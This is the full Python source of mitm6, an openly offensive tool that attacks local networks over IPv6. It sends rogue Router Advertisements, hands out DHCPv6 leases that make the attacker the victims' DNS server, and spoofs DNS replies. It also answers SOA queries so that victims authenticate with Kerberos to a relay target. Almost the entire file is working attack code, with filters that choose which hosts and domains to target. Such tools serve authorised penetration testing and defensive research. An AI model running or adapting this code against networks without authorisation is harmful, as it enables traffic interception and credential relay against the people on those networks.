from __future__ import unicode_literals
from scapy.all import sniff, ls, ARP, IPv6, DNS, DNSRR, Ether, conf, IP, UDP, DNSRRSOA
from twisted.internet import reactor
from twisted.internet.protocol import ProcessProtocol, DatagramProtocol
from scapy.layers.dhcp6 import *
from scapy.layers.inet6 import ICMPv6ND_RA
from scapy.sendrecv import sendp
from twisted.internet import task, threads
from builtins import str
import os
import json
import random
import ipaddress
import netifaces
import sys
import argparse
import socket
import builtins

# Globals
pcdict = {}
arptable = {}
try:
    with open('arp.cache', 'r') as arpcache:
        arptable = json.load(arpcache)
except IOError:
    pass

# Config class - contains runtime config
class Config(object):
    def __init__(self, args):
        # IP autodiscovery / config override
        if args.interface is None:
            self.dgw = netifaces.gateways()['default']
            self.default_if = self.dgw[netifaces.AF_INET][1]
        else:
            self.default_if = args.interface
        if args.ipv4 is None:
            self.v4addr = netifaces.ifaddresses(self.default_if)[netifaces.AF_INET][0]['addr']
        else:
            self.v4addr = args.ipv4
        if args.ipv6 is None:
            try:
                self.v6addr = None
                addrs = netifaces.ifaddresses(self.default_if)[netifaces.AF_INET6]
                for addr in addrs:
                    if 'fe80::' in addr['addr']:
                        self.v6addr = addr['addr']
            except KeyError:
                self.v6addr = None
            if not self.v6addr:
                print('Error: The interface {0} does not have an IPv6 link-local address assigned. Make sure IPv6 is activated on this interface.'.format(self.default_if))
                sys.exit(1)
        else:
            self.v6addr = args.ipv6
        if args.mac is None:
            self.macaddr = netifaces.ifaddresses(self.default_if)[netifaces.AF_LINK][0]['addr']
        else:
            self.macaddr = args.mac

        if '%' in self.v6addr:
            self.v6addr = self.v6addr[:self.v6addr.index('%')]
        # End IP autodiscovery

        # This is partly static, partly filled in from the autodiscovery above
        self.ipv6prefix = 'fe80::' #link-local
        self.selfaddr = self.v6addr
        self.selfmac = self.macaddr
        self.ipv6cidr = '64'
        self.selfipv4 = self.v4addr
        self.selfduid = DUID_LL(lladdr = self.macaddr)
        self.selfptr = ipaddress.ip_address(str(self.selfaddr)).reverse_pointer + '.'
        self.ipv6noaddr = random.randint(1,9999)
        self.ipv6noaddrc = 1
        # Relay target
        if args.relay:
            self.relay = args.relay.lower()
        else:
            self.relay = None
        # DNS allowlist / blocklist options
        self.dns_allowlist, self.dns_ipv6_allowlist = parse_filter_list(args.domain)
        self.dns_blocklist, self.dns_ipv6_blocklist = parse_filter_list(args.blocklist)
        # Hostname (DHCPv6 FQDN) and IPv6 allowlist / blocklist options
        self.host_allowlist, self.host_ipv6_allowlist = parse_filter_list(args.host_allowlist)
        self.host_blocklist, self.host_ipv6_blocklist = parse_filter_list(args.host_blocklist)
        # Should DHCPv6 queries that do not specify a FQDN be ignored?
        self.ignore_nofqdn = args.ignore_nofqdn
        # Local domain to advertise
        # If no localdomain is specified, use the first dnsdomain
        if args.localdomain is None:
            try:
                self.localdomain = self.dns_allowlist[0]
            except IndexError:
                self.localdomain = None
        else:
            self.localdomain = args.localdomain.lower()

        self.debug = args.debug
        self.verbose = args.verbose
        # End of config

# Parse an IPv6 address string (stripping brackets and zone IDs)
def parse_ipv6_address(value):
    if not value:
        return None
    val = str(value).strip()
    if ':' not in val:
        return None
    if val.startswith('[') and val.endswith(']'):
        val = val[1:-1]
    if '%' in val:
        val = val.split('%', 1)[0]
    try:
        return ipaddress.IPv6Address(str(val))
    except ValueError:
        return None

# Parse an IPv6 address or CIDR network string (stripping brackets and zone IDs)
def parse_ipv6_network(value):
    if not value:
        return None
    val = str(value).strip()
    if ':' not in val:
        return None
    if val.startswith('[') and val.endswith(']'):
        val = val[1:-1]
    prefix = None
    if '/' in val:
        val, prefix = val.rsplit('/', 1)
    if val.startswith('[') and val.endswith(']'):
        val = val[1:-1]
    if '%' in val:
        val = val.split('%', 1)[0]
    if prefix is not None:
        val = '%s/%s' % (val, prefix)
    try:
        return ipaddress.IPv6Network(str(val), strict=False)
    except ValueError:
        return None

# Format an IPv6Network for human-readable output
def format_ipv6_net(net):
    if net.prefixlen == 128:
        return str(net.network_address)
    return str(net)

# Split filter arguments into domain/hostname substrings and IPv6 networks
def parse_filter_list(entries):
    domains = []
    ipv6_nets = []
    for entry in entries:
        net = parse_ipv6_network(entry)
        if net is not None:
            ipv6_nets.append(net)
        else:
            if ':' in str(entry):
                print('Warning: Invalid IPv6 address or network in filter list: %s' % entry)
            domains.append(entry.lower())
    return domains, ipv6_nets

# Target class - defines the host we are targetting
class Target(object):
    def __init__(self, mac, host, ipv4=None, ipv6=None):
        self.mac = mac
        # Make sure the host is in unicode
        try:
            self.host = host.decode("utf-8")
        except builtins.AttributeError:
            # Already in unicode
            self.host = host
        if ipv4 is not None:
            self.ipv4 = ipv4
        else:
            #Set the IP from the arptable if it is there
            try:
                self.ipv4 = arptable[mac]
            except KeyError:
                self.ipv4 = ''
        self.ipv6 = set()
        if ipv6 is not None:
            self.add_ipv6(ipv6)

    def add_ipv6(self, addr):
        parsed = addr if isinstance(addr, ipaddress.IPv6Address) else parse_ipv6_address(addr)
        if parsed is not None:
            self.ipv6.add(parsed)

    def __str__(self):
        return 'mac=%s host=%s ipv4=%s' % (self.mac, str(self.host), self.ipv4)

    def __repr__(self):
        return '<Target %s>' % self.__str__()

def get_fqdn(dhcp6packet):
    try:
        fqdn = dhcp6packet[DHCP6OptClientFQDN].fqdn
        if fqdn[-1] == '.':
            return fqdn[:-1]
        else:
            return fqdn
    #if not specified
    except KeyError:
        return ''

def send_dhcp_advertise(p, basep, target):
    global ipv6noaddrc
    resp = Ether(dst=basep.src)/IPv6(src=config.selfaddr, dst=basep[IPv6].src)/UDP(sport=547, dport=546) #base packet
    resp /= DHCP6_Advertise(trid=p.trid)
    #resp /= DHCP6OptPref(prefval = 255)
    resp /= DHCP6OptClientId(duid=p[DHCP6OptClientId].duid)
    resp /= DHCP6OptServerId(duid=config.selfduid)
    resp /= DHCP6OptDNSServers(dnsservers=[config.selfaddr])
    if config.localdomain:
        resp /= DHCP6OptDNSDomains(dnsdomains=[config.localdomain])
    if target.ipv4 != '':
        addr = config.ipv6prefix + target.ipv4.replace('.', ':')
    else:
        addr = config.ipv6prefix + '%d:%d' % (config.ipv6noaddr, config.ipv6noaddrc)
        config.ipv6noaddrc += 1
    target.add_ipv6(addr)
    opt = DHCP6OptIAAddress(preflft=300, validlft=300, addr=addr)
    resp /= DHCP6OptIA_NA(ianaopts=[opt], T1=200, T2=250, iaid=p[DHCP6OptIA_NA].iaid)
    sendp(resp, iface=config.default_if, verbose=False)

def send_dhcp_reply(p, basep):
    resp = Ether(dst=basep.src)/IPv6(src=config.selfaddr, dst=basep[IPv6].src)/UDP(sport=547, dport=546) #base packet
    resp /= DHCP6_Reply(trid=p.trid)
    #resp /= DHCP6OptPref(prefval = 255)
    resp /= DHCP6OptClientId(duid=p[DHCP6OptClientId].duid)
    resp /= DHCP6OptServerId(duid=config.selfduid)
    resp /= DHCP6OptDNSServers(dnsservers=[config.selfaddr])
    if config.localdomain:
        resp /= DHCP6OptDNSDomains(dnsdomains=[config.localdomain])
    try:
        opt = p[DHCP6OptIAAddress]
        resp /= DHCP6OptIA_NA(ianaopts=[opt], T1=200, T2=250, iaid=p[DHCP6OptIA_NA].iaid)
        sendp(resp, iface=config.default_if, verbose=False)
    except IndexError:
        # Some hosts don't send back this layer for some reason, ignore those
        if config.debug or config.verbose:
            print('Ignoring DHCPv6 packet from %s: Missing DHCP6OptIAAddress layer' % basep.src)

def get_dns_client_info(p):
    mac = getattr(p, 'src', None)
    target = pcdict.get(mac) if mac else None
    fqdn = ''
    ipv6_addrs = set()
    if IPv6 in p:
        src_v6 = parse_ipv6_address(p[IPv6].src)
        if src_v6 is not None:
            ipv6_addrs.add(src_v6)
        if target is not None:
            fqdn = target.host
            ipv6_addrs.update(target.ipv6)
            if src_v6 is not None and src_v6.is_link_local:
                target.ipv6.add(src_v6)
    elif IP in p:
        if target is not None and (not target.ipv4 or target.ipv4 == p[IP].src):
            fqdn = target.host
            ipv6_addrs.update(target.ipv6)
    return fqdn, ipv6_addrs

def send_dns_reply(p):
    if IPv6 in p:
        ip = p[IPv6]
        resp = Ether(dst=p.src, src=p.dst)/IPv6(dst=ip.src, src=ip.dst)/UDP(dport=ip.sport, sport=ip.dport)
    else:
        ip = p[IP]
        resp = Ether(dst=p.src, src=p.dst)/IP(dst=ip.src, src=ip.dst)/UDP(dport=ip.sport, sport=ip.dport)
    dns = p[DNS]
    # only reply to IN, and to messages that dont contain answers
    if dns.qd.qclass != 1 or dns.qr != 0:
        return
    # Make sure the requested name is in unicode here
    reqname = dns.qd.qname.decode()
    fqdn, ipv6_addrs = get_dns_client_info(p)
    # A query
    if dns.qd.qtype == 1:
        rdata = config.selfipv4
    # AAAA query
    elif dns.qd.qtype == 28:
        rdata = config.selfaddr
    # PTR query
    elif dns.qd.qtype == 12:
        # To reply for PTR requests for our own hostname
        # comment the return statement
        return
        if reqname == config.selfptr:
            #We reply with attacker.domain
            rdata = 'attacker.%s' % config.localdomain
        else:
            return
    # SOA query
    elif dns.qd.qtype == 6 and config.relay:
        if not should_spoof_dns(reqname, ipv6_addrs=ipv6_addrs, fqdn=fqdn, check_domain_allowlist=False):
            if config.verbose or config.debug:
                print('Ignored query for %s from %s' % (reqname, ip.src))
            return
        if dns.opcode == 5:
            if config.verbose or config.debug:
                print('Dynamic update found, refusing it to trigger auth')
            resp /= DNS(id=dns.id, qr=1, qd=dns.qd, ns=dns.ns, opcode=5, rcode=5)
            sendp(resp, verbose=False)
        else:
            rdata = config.selfaddr
            resp /= DNS(id=dns.id, qr=1, qd=dns.qd, nscount=1, arcount=1, ancount=1, an=DNSRRSOA(rrname=dns.qd.qname, ttl=100, mname="%s." % config.relay, rname="mitm6", serial=1337, type=dns.qd.qtype),
                        ns=DNSRR(rrname=dns.qd.qname, ttl=100, rdata=config.relay, type=2),
                        ar=DNSRR(rrname=config.relay, type=1, rclass=1, ttl=300, rdata=config.selfipv4))
            sendp(resp, verbose=False)
            if config.verbose or config.debug:
                print('Sent SOA reply')
        return
    #Not handled
    else:
        return
    if should_spoof_dns(reqname, ipv6_addrs=ipv6_addrs, fqdn=fqdn):
        resp /= DNS(id=dns.id, qr=1, qd=dns.qd, an=DNSRR(rrname=dns.qd.qname, ttl=100, rdata=rdata, type=dns.qd.qtype))
        try:
            sendp(resp, iface=config.default_if, verbose=False)
        except socket.error as e:
            print('Error sending spoofed DNS')
            print(e)
            if config.debug:
                ls(resp)
        print('Sent spoofed reply for %s to %s' % (reqname, ip.src))
    else:
        if config.verbose or config.debug:
            print('Ignored query for %s from %s' % (reqname, ip.src))

# Helper function to check whether any element in the list "matches" value
def matches_list(value, target_list):
    testvalue = value.lower()
    for test in target_list:
        if test in testvalue:
            return True
    return False

# Helper function to check whether any IPv6 address matches any network in target_nets
def matches_ipv6_list(ipv6_addrs, target_nets):
    if not target_nets or not ipv6_addrs:
        return False
    for addr in ipv6_addrs:
        parsed = addr if isinstance(addr, ipaddress.IPv6Address) else parse_ipv6_address(addr)
        if parsed is None:
            continue
        for net in target_nets:
            if parsed in net:
                return True
    return False

# Extract an IPv6 address encoded in ipv6-literal.net or ip6.arpa DNS names
def extract_dns_ipv6(dnsname):
    if not dnsname:
        return None
    name = str(dnsname).lower().rstrip('.')
    if name.endswith('.ipv6-literal.net'):
        label = name[:-len('.ipv6-literal.net')]
        if 's' in label:
            label = label.split('s', 1)[0]
        return parse_ipv6_address(label.replace('-', ':'))
    if name.endswith('.ip6.arpa'):
        nibbles = name[:-len('.ip6.arpa')].split('.')
        if len(nibbles) == 32 and all(len(n) == 1 for n in nibbles):
            rev = ''.join(reversed(nibbles))
            candidate = ':'.join(rev[i:i + 4] for i in range(0, 32, 4))
            return parse_ipv6_address(candidate)
    return None

# Check host-level allowlist / blocklist (FQDN and IPv6)
def should_spoof_host(fqdn, ipv6_addrs=None, debug_dhcpv6=False):
    ipv6_list = list(ipv6_addrs) if ipv6_addrs else []
    src_desc = fqdn or (', '.join(str(a) for a in ipv6_list) if ipv6_list else 'unknown')
    # Blocklist takes precedence over allowlist
    if matches_ipv6_list(ipv6_list, config.host_ipv6_blocklist):
        if debug_dhcpv6 and config.debug:
            print('Ignoring DHCPv6 packet from %s: IPv6 address matches blocklist' % src_desc)
        return False
    if fqdn and matches_list(fqdn, config.host_blocklist):
        if debug_dhcpv6 and config.debug:
            print('Ignoring DHCPv6 packet from %s: FQDN matches blocklist ' % fqdn)
        return False
    # If any host allowlist exists, host should match at least one allowlist entry
    if config.host_allowlist or config.host_ipv6_allowlist:
        ipv6_matched = matches_ipv6_list(ipv6_list, config.host_ipv6_allowlist)
        fqdn_matched = bool(fqdn) and matches_list(fqdn, config.host_allowlist)
        if not ipv6_matched and not fqdn_matched:
            if not fqdn and config.host_allowlist:
                return True
            if debug_dhcpv6 and config.debug:
                if not fqdn or (config.host_ipv6_allowlist and not config.host_allowlist):
                    print('Ignoring DHCPv6 packet from %s: IPv6 address not in allowlist' % src_desc)
                else:
                    print('Ignoring DHCPv6 packet from %s: FQDN not in allowlist ' % fqdn)
            return False
    return True

# Should we spoof the queried name?
def should_spoof_dns(dnsname, ipv6_addrs=None, fqdn='', check_domain_allowlist=True):
    if not should_spoof_host(fqdn, ipv6_addrs=ipv6_addrs, debug_dhcpv6=False):
        return False
    # If allowlist exists, queried domain and/or client IPv6 should match
    if check_domain_allowlist and config.dns_allowlist and not matches_list(dnsname, config.dns_allowlist):
        return False
    if config.dns_ipv6_allowlist and not matches_ipv6_list(ipv6_addrs, config.dns_ipv6_allowlist):
        return False
    # If there are any entries in the blocklist, make sure it doesnt match against any
    if matches_list(dnsname, config.dns_blocklist):
        return False
    if matches_ipv6_list(ipv6_addrs, config.dns_ipv6_blocklist):
        return False
    queried_ipv6 = extract_dns_ipv6(dnsname)
    if queried_ipv6 is not None:
        if matches_ipv6_list([queried_ipv6], config.dns_ipv6_blocklist) or matches_ipv6_list([queried_ipv6], config.host_ipv6_blocklist):
            return False
    return True

# Should we reply to this host?
def should_spoof_dhcpv6(fqdn, ipv6_addrs=None):
    # Check host blocklists / allowlists, and honor --ignore-nofqdn when no FQDN is specified
    if not fqdn and config.ignore_nofqdn:
        if config.debug:
            print('Ignoring DHCPv6 packet: Missing FQDN option')
        return False
    return should_spoof_host(fqdn, ipv6_addrs=ipv6_addrs, debug_dhcpv6=True)

# Get a target object if it exists, otherwise, create it
def get_target(p):
    mac = p.src
    try:
        fqdn = get_fqdn(p)
    except IndexError:
        fqdn = ''
    if mac in pcdict:
        target = pcdict[mac]
        if fqdn and not target.host:
            try:
                target.host = fqdn.decode("utf-8")
            except builtins.AttributeError:
                target.host = fqdn
        if not target.ipv4 and mac in arptable:
            target.ipv4 = arptable[mac]
    else:
        target = Target(mac, fqdn)
        pcdict[mac] = target
    if IPv6 in p:
        target.add_ipv6(p[IPv6].src)
    try:
        if DHCP6OptIAAddress in p:
            target.add_ipv6(p[DHCP6OptIAAddress].addr)
    except (IndexError, KeyError, AttributeError):
        pass
    return target

def get_dhcpv6_ipv6_addrs(p, target):
    addrs = set(target.ipv6)
    if IPv6 in p:
        parsed = parse_ipv6_address(p[IPv6].src)
        if parsed is not None:
            addrs.add(parsed)
    try:
        if DHCP6OptIAAddress in p:
            ia_addr = parse_ipv6_address(p[DHCP6OptIAAddress].addr)
            if ia_addr is not None:
                addrs.add(ia_addr)
    except (IndexError, KeyError, AttributeError):
        pass
    if target.ipv4 != '':
        v4_ll = parse_ipv6_address(config.ipv6prefix + target.ipv4.replace('.', ':'))
        if v4_ll is not None:
            addrs.add(v4_ll)
    return addrs

# Parse a packet
def parsepacket(p):
    if DHCP6_Solicit in p:
        target = get_target(p)
        if should_spoof_dhcpv6(target.host, get_dhcpv6_ipv6_addrs(p, target)):
            send_dhcp_advertise(p[DHCP6_Solicit], p, target)
    if DHCP6_Request in p:
        target = get_target(p)
        if p[DHCP6OptServerId].duid == config.selfduid and should_spoof_dhcpv6(target.host, get_dhcpv6_ipv6_addrs(p, target)):
            send_dhcp_reply(p[DHCP6_Request], p)
            print('IPv6 address %s is now assigned to %s' % (p[DHCP6OptIA_NA].ianaopts[0].addr, pcdict[p.src]))
    if DHCP6_Renew in p:
        target = get_target(p)
        if p[DHCP6OptServerId].duid == config.selfduid and should_spoof_dhcpv6(target.host, get_dhcpv6_ipv6_addrs(p, target)):
            send_dhcp_reply(p[DHCP6_Renew],p)
            print('Renew reply sent to %s' % p[DHCP6OptIA_NA].ianaopts[0].addr)
    if ARP in p:
        arpp = p[ARP]
        if arpp.op == 2:
            #Arp is-at package, update internal arp table
            arptable[arpp.hwsrc] = arpp.psrc
    if DNS in p:
        if p.dst == config.selfmac:
            send_dns_reply(p)

def setupFakeDns():
    # We bind to port 53 to prevent ICMP port unreachable packets being sent
    # actual responses are sent by scapy
    sock = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
    fulladdr = config.v6addr+ '%' + config.default_if
    addrinfo = socket.getaddrinfo(fulladdr, 53, socket.AF_INET6, socket.SOCK_DGRAM)
    sock.bind(addrinfo[0][4])
    sock.setblocking(0)
    # Bind IPv4 as well
    sock2 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    fulladdr = config.v4addr
    addrinfo = socket.getaddrinfo(fulladdr, 53, socket.AF_INET, socket.SOCK_DGRAM)
    sock2.bind(addrinfo[0][4])
    sock2.setblocking(0)
    return sock, sock2

def send_ra():
    # Send a Router Advertisement with the "managed" and "other" flag set, which should cause clients to use DHCPv6 and ask us for addresses
    # routerlifetime is set to 0 in order to not adverise ourself as a gateway (RFC4861, section 4.2)
    p = Ether(src=config.selfmac, dst='33:33:00:00:00:01')/IPv6(src=config.selfaddr, dst='ff02::1')/ICMPv6ND_RA(M=1, O=1, routerlifetime=0)
    sendp(p, iface=config.default_if, verbose=False)

# Whether packet capturing should stop
def should_stop(_):
    return not reactor.running

def shutdownnotice():
    print('')
    print('Shutting down packet capture after next packet...')
    # print(pcdict)
    # print(arptable)
    with open('arp.cache','w') as arpcache:
        arpcache.write(json.dumps(arptable))

def print_err(failure):
    print('An error occurred while sending a packet: %s\nNote that root privileges are required to run mitm6' % failure.getErrorMessage())

def main():
    global config
    parser = argparse.ArgumentParser(description='mitm6 - pwning IPv4 via IPv6\nFor help or reporting issues, visit https://github.com/dirkjanm/mitm6', formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("-i", "--interface", type=str, metavar='INTERFACE', help="Interface to use (default: autodetect)")
    parser.add_argument("-l", "--localdomain", type=str, metavar='LOCALDOMAIN', help="Domain name to use as DNS search domain (default: use first DNS domain)")
    parser.add_argument("-4", "--ipv4", type=str, metavar='ADDRESS', help="IPv4 address to send packets from (default: autodetect)")
    parser.add_argument("-6", "--ipv6", type=str, metavar='ADDRESS', help="IPv6 link-local address to send packets from (default: autodetect)")
    parser.add_argument("-m", "--mac", type=str, metavar='ADDRESS', help="Custom mac address - probably breaks stuff (default: mac of selected interface)")
    parser.add_argument("-a", "--no-ra", action='store_true', help="Do not advertise ourselves (useful for networks which detect rogue Router Advertisements)")
    parser.add_argument("-r", "--relay", type=str, metavar='TARGET', help="Authentication relay target, will be used as fake DNS server hostname to trigger Kerberos auth")
    parser.add_argument("-v", "--verbose", action='store_true', help="Show verbose information")
    parser.add_argument("--debug", action='store_true', help="Show debug information")

    filtergroup = parser.add_argument_group("Filtering options")
    filtergroup.add_argument("-d", "--domain", action='append', default=[], metavar='DOMAIN', help="Domain name or IPv6 address/subnet to filter DNS queries on (Allowlist principle, multiple can be specified.)")
    filtergroup.add_argument("-b", "--blocklist", "--blacklist", action='append', default=[], metavar='DOMAIN', help="Domain name or IPv6 address/subnet to filter DNS queries on (Blocklist principle, multiple can be specified.)")
    filtergroup.add_argument("-hw", "-ha", "--host-allowlist", "--host-whitelist", action='append', default=[], metavar='DOMAIN', help="Hostname (FQDN) or IPv6 address/subnet to filter DHCPv6 and DNS queries on (Allowlist principle, multiple can be specified.)")
    filtergroup.add_argument("-hb", "--host-blocklist", "--host-blacklist", action='append', default=[], metavar='DOMAIN', help="Hostname (FQDN) or IPv6 address/subnet to filter DHCPv6 and DNS queries on (Blocklist principle, multiple can be specified.)")
    filtergroup.add_argument("--ignore-nofqdn", action='store_true', help="Ignore DHCPv6 queries that do not contain the Fully Qualified Domain Name (FQDN) option.")

    args = parser.parse_args()
    config = Config(args)

    dns_allow_entries = config.dns_allowlist + [format_ipv6_net(n) for n in config.dns_ipv6_allowlist]
    dns_block_entries = config.dns_blocklist + [format_ipv6_net(n) for n in config.dns_ipv6_blocklist]
    host_allow_entries = config.host_allowlist + [format_ipv6_net(n) for n in config.host_ipv6_allowlist]
    host_block_entries = config.host_blocklist + [format_ipv6_net(n) for n in config.host_ipv6_blocklist]

    print('Starting mitm6 using the following configuration:')
    print('Primary adapter: %s [%s]' % (config.default_if, config.selfmac))
    print('IPv4 address: %s' % config.selfipv4)
    print('IPv6 address: %s' % config.selfaddr)
    if config.localdomain is not None:
        print('DNS local search domain: %s' % config.localdomain)
    if not dns_allow_entries and not dns_block_entries:
        print('Warning: Not filtering on any domain, mitm6 will reply to all DNS queries.\nUnless this is what you want, specify at least one domain with -d')
    else:
        if not dns_allow_entries:
            print('DNS allowlist: *')
        else:
            print('DNS allowlist: %s' % ', '.join(dns_allow_entries))
            if config.relay and config.dns_allowlist and len([matching for matching in config.dns_allowlist if matching in config.relay]) == 0:
                print('Warning: Relay target is specified but the DNS query allowlist does not contain the target name.')
        if dns_block_entries:
            print('DNS blocklist: %s' % ', '.join(dns_block_entries))
    if host_allow_entries:
        print('Hostname allowlist: %s' % ', '.join(host_allow_entries))
    if host_block_entries:
        print('Hostname blocklist: %s' % ', '.join(host_block_entries))

    #Main packet capture thread
    d = threads.deferToThread(sniff, iface=config.default_if, filter="ip6 proto \\udp or arp or udp port 53", prn=lambda x: reactor.callFromThread(parsepacket, x), stop_filter=should_stop)
    d.addErrback(print_err)

    #RA loop
    if not args.no_ra:
        loop = task.LoopingCall(send_ra)
        d = loop.start(30.0)
        d.addErrback(print_err)

    # Set up DNS
    dnssock, dnssock2 = setupFakeDns()
    reactor.adoptDatagramPort(dnssock.fileno(), socket.AF_INET6, DatagramProtocol())
    reactor.adoptDatagramPort(dnssock2.fileno(), socket.AF_INET, DatagramProtocol())

    reactor.addSystemEventTrigger('before', 'shutdown', shutdownnotice)
    reactor.run()

if __name__ == '__main__':
    main()
